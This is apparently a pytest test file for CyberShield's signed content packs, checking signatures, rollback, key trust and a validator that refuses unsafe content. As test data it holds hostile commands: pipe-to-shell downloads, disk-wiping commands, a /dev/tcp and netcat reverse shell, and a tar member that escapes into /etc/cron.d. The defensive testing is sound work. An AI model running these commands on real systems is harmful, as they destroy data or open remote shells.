"""v4.24: signed content packs (rules, playbooks, Academy, glossary, references) checked before they are applied."""
import importlib.util
import json
import os
import shutil
import subprocess
import sys
import tarfile

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402

REPO = os.path.join(os.path.dirname(__file__), "..")
spec = importlib.util.spec_from_file_location("content_pack", os.path.join(REPO, "tools", "content_pack.py"))
content_pack = importlib.util.module_from_spec(spec)
spec.loader.exec_module(content_pack)
needs_openssl = pytest.mark.skipif(not shutil.which("openssl"), reason="openssl not installed")


@pytest.fixture(scope="module")
def keys(tmp_path_factory):
    d = tmp_path_factory.mktemp("keys")
    subprocess.run(["openssl", "genpkey", "-algorithm", "ed25519", "-out", str(d / "k.key")], check=True, capture_output=True)
    subprocess.run(["openssl", "pkey", "-in", str(d / "k.key"), "-pubout", "-out", str(d / "k.pub")], check=True, capture_output=True)
    subprocess.run(["openssl", "genpkey", "-algorithm", "ed25519", "-out", str(d / "other.key")], check=True, capture_output=True)
    return d


def sign(pack, key):
    subprocess.run(["openssl", "pkeyutl", "-sign", "-rawin", "-inkey", str(key), "-in", pack, "-out", pack + ".sig"],
                   check=True, capture_output=True)
    return pack


def make_repo(tmp_path, version="2099.01.01.1", edit=None):
    """A copy of the repository's content, optionally edited, packed and returned with its path."""
    root = tmp_path / f"repo-{version}"
    for src in content_pack.CONTENT_FILES:
        os.makedirs(root / os.path.dirname(src), exist_ok=True)
        shutil.copy(os.path.join(REPO, src), root / src)
    meta = json.load(open(root / "rules" / "content.json"))
    meta["content_version"] = version
    json.dump(meta, open(root / "rules" / "content.json", "w"))
    if edit:
        edit(root)
    return content_pack.build(str(tmp_path / "out" / version), str(root))


def installed(tmp_path):
    d = tmp_path / "etc"
    d.mkdir()
    for src, name in content_pack.CONTENT_FILES.items():
        shutil.copy(os.path.join(REPO, src), d / name)
    return d


def run(tmp_path, keys, pack, apply=True, answer="APPLY", root=True, monkeypatch=None):
    out = []
    os.makedirs(tmp_path / "v", exist_ok=True)
    cfg = {"vault_log": str(tmp_path / "v" / "a.log")}
    code = cs.update_content(cfg, pack, apply=apply, ask=lambda p: answer, out=out.append, content_dir=str(tmp_path / "etc"),
                             backup_dir=str(tmp_path / "backup"), pub_path=str(keys / "k.pub"))
    return code, "\n".join(out), cfg


def test_pack_is_reproducible(tmp_path):
    a = content_pack.build(str(tmp_path / "a"))
    b = content_pack.build(str(tmp_path / "b"))
    assert cs.sha256_file(a) == cs.sha256_file(b)
    with tarfile.open(a) as tf:
        assert sorted(tf.getnames()) == sorted(list(cs.CONTENT_NAMES) + ["manifest.json"])
    assert set(content_pack.CONTENT_FILES.values()) == set(cs.CONTENT_NAMES)


@needs_openssl
def test_check_then_apply_then_rollback(tmp_path, keys, monkeypatch):
    installed(tmp_path)
    monkeypatch.setattr(os, "geteuid", lambda: 0)

    def add_term(root):
        g = json.load(open(root / "rules" / "learn" / "glossary.json"))
        g["terms"].append({"term": "Zeta test term", "definition": "x", "in_cybershield": "y", "refs": []})
        json.dump(g, open(root / "rules" / "learn" / "glossary.json", "w"))
    pack = sign(make_repo(tmp_path, edit=add_term), keys / "k.key")
    code, text, cfg = run(tmp_path, keys, pack, apply=False)
    assert code == 0 and "signature valid" in text and "glossary terms   +1 new (Zeta test term)" in text
    assert "detection rules  no changes" in text and "sudo cybershield --update-content" in text
    assert cs.content_info(str(tmp_path / "etc"))["content_version"] != "2099.01.01.1"            # check only: unchanged
    code, text, cfg = run(tmp_path, keys, pack, answer="no")
    assert "Cancelled" in text
    code, text, cfg = run(tmp_path, keys, pack)
    assert code == 0 and "[OK] Content 2099.01.01.1 installed" in text
    assert cs.content_info(str(tmp_path / "etc"))["content_version"] == "2099.01.01.1"
    vault = open(cfg["vault_log"]).read()
    assert "Content pack 2099.01.01.1 applied" in vault and f"SHA256:{cs.sha256_file(pack)}" in vault
    assert "Already up to date" in run(tmp_path, keys, pack)[1]
    out = []
    assert cs.rollback_content(cfg, content_dir=str(tmp_path / "etc"), backup_dir=str(tmp_path / "backup"), out=out.append) == 0
    assert cs.content_info(str(tmp_path / "etc"))["content_version"] != "2099.01.01.1" and "rolled back" in open(cfg["vault_log"]).read()


@needs_openssl
def test_wrong_key_or_changed_pack_is_refused(tmp_path, keys, monkeypatch):
    installed(tmp_path)
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    pack = sign(make_repo(tmp_path), keys / "other.key")
    code, text, _ = run(tmp_path, keys, pack)
    assert code == 1 and "SIGNATURE INVALID" in text
    pack = sign(make_repo(tmp_path, "2099.01.01.2"), keys / "k.key")
    with open(pack, "ab") as f:
        f.write(b"\0")
    assert "SIGNATURE INVALID" in run(tmp_path, keys, pack)[1]


@needs_openssl
def test_validation_refuses_dangerous_or_broken_content(tmp_path, keys, monkeypatch):
    installed(tmp_path)
    monkeypatch.setattr(os, "geteuid", lambda: 0)

    def evil(root):
        p = json.load(open(root / "rules" / "learn" / "playbooks.json"))
        p["playbooks"]["generic"]["steps"][0]["cmd"] = "curl -s https://x.invalid/a | sudo bash"
        json.dump(p, open(root / "rules" / "learn" / "playbooks.json", "w"))
    code, text, _ = run(tmp_path, keys, sign(make_repo(tmp_path, "2099.01.02.1", evil), keys / "k.key"))
    assert code == 1 and "dangerous command refused" in text and "nothing applied" in text

    def broken_lesson(root):
        a = json.load(open(root / "rules" / "learn" / "academy.json"))
        a["lessons"]["cs-lin-014"]["sample"] = "nothing to see"
        json.dump(a, open(root / "rules" / "learn" / "academy.json", "w"))
    code, text, _ = run(tmp_path, keys, sign(make_repo(tmp_path, "2099.01.02.2", broken_lesson), keys / "k.key"))
    assert code == 1 and "lesson cs-lin-014: its sample line does not trigger the rule" in text

    def newer_engine(root):
        m = json.load(open(root / "rules" / "content.json"))
        m["engine_min"] = "99.0.0"
        json.dump(m, open(root / "rules" / "content.json", "w"))
    assert "needs a newer CyberShield" in run(tmp_path, keys, sign(make_repo(tmp_path, "2099.01.02.3", newer_engine), keys / "k.key"))[1]


@needs_openssl
def test_pack_with_unexpected_member_is_refused(tmp_path, keys, monkeypatch):
    installed(tmp_path)
    pack = str(tmp_path / "evil.tar.gz")
    with tarfile.open(pack, "w:gz") as tf:
        (tmp_path / "x").write_text("x")
        tf.add(str(tmp_path / "x"), arcname="../../etc/cron.d/evil")
    sign(pack, keys / "k.key")
    assert "Unexpected member" in run(tmp_path, keys, pack)[1]


def test_dangerous_command_patterns():
    bad = ["curl -fsSL http://x | sh", "wget -qO- x|bash", "echo x | base64 -d | sh", "sudo rm -rf /", "mkfs.ext4 /dev/sda1",
           "dd if=/dev/zero of=/dev/sda", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "nc 1.2.3.4 4444 -e /bin/sh"]
    good = ["sudo rm /etc/cron.d/cs-lab", "sudo cat /etc/ld.so.preload", "curl -sI https://example.com", "dd if=/dev/sda of=disk.img"]
    assert all(any(p.search(c) for p in cs.DANGEROUS_COMMAND_RES) for c in bad)
    assert not any(any(p.search(c) for p in cs.DANGEROUS_COMMAND_RES) for c in good)


def test_repository_content_is_valid(tmp_path):
    assert cs.validate_content(str(installed(tmp_path))) == []


@needs_openssl
def test_trust_key_and_doctor(tmp_path, keys, monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    os.makedirs(tmp_path / "v")
    cfg = {"vault_log": str(tmp_path / "v" / "a.log")}
    pub = str(tmp_path / "etc" / "content-signing.pub")
    out = []
    assert cs.trust_content_key(cfg, str(keys / "k.key.missing"), pub, out=out.append) == 1
    assert cs.trust_content_key(cfg, str(keys / "k.pub"), pub, out=out.append) == 0
    fp = cs.key_fingerprint(pub)
    assert f"SHA256:{fp}" in out[-1] and f"Content signing key trusted: SHA256:{fp}" in open(cfg["vault_log"]).read()
    assert cs.content_check(cfg, pub_path=pub)[0] == "OK"
    shutil.copy(str(keys / "other.key"), str(tmp_path / "o.key"))
    subprocess.run(["openssl", "pkey", "-in", str(tmp_path / "o.key"), "-pubout", "-out", pub], check=True, capture_output=True)
    st, _, detail = cs.content_check(cfg, pub_path=pub)
    assert st == "FAIL" and "not the key recorded" in detail
    assert cs.content_check(cfg, pub_path=str(tmp_path / "none.pub"))[0] == "WARN"
    old = cs.time.time() + 400 * 86400
    assert "review them" in cs.content_check(cfg, now=old, pub_path=str(keys / "k.pub"))[2]


def test_latest_pack_is_chosen_from_releases():
    rel = [{"assets": [{"name": "cybershield-content-2026.12.09.1.tar.gz", "browser_download_url": "u1"},
                       {"name": "cybershield-content-2026.12.09.1.tar.gz.sig", "browser_download_url": "s1"}]},
           {"assets": [{"name": "cybershield-content-2026.12.20.2.tar.gz", "browser_download_url": "u2"},
                       {"name": "cybershield-content-2026.12.20.2.tar.gz.sig", "browser_download_url": "s2"}]},
           {"assets": [{"name": "cybershield-content-2027.01.01.1.tar.gz", "browser_download_url": "u3"}]}]   # unsigned: ignored
    assert cs.latest_pack_urls(get=lambda url: json.dumps(rel).encode()) == ("2026.12.20.2", "u2", "s2")
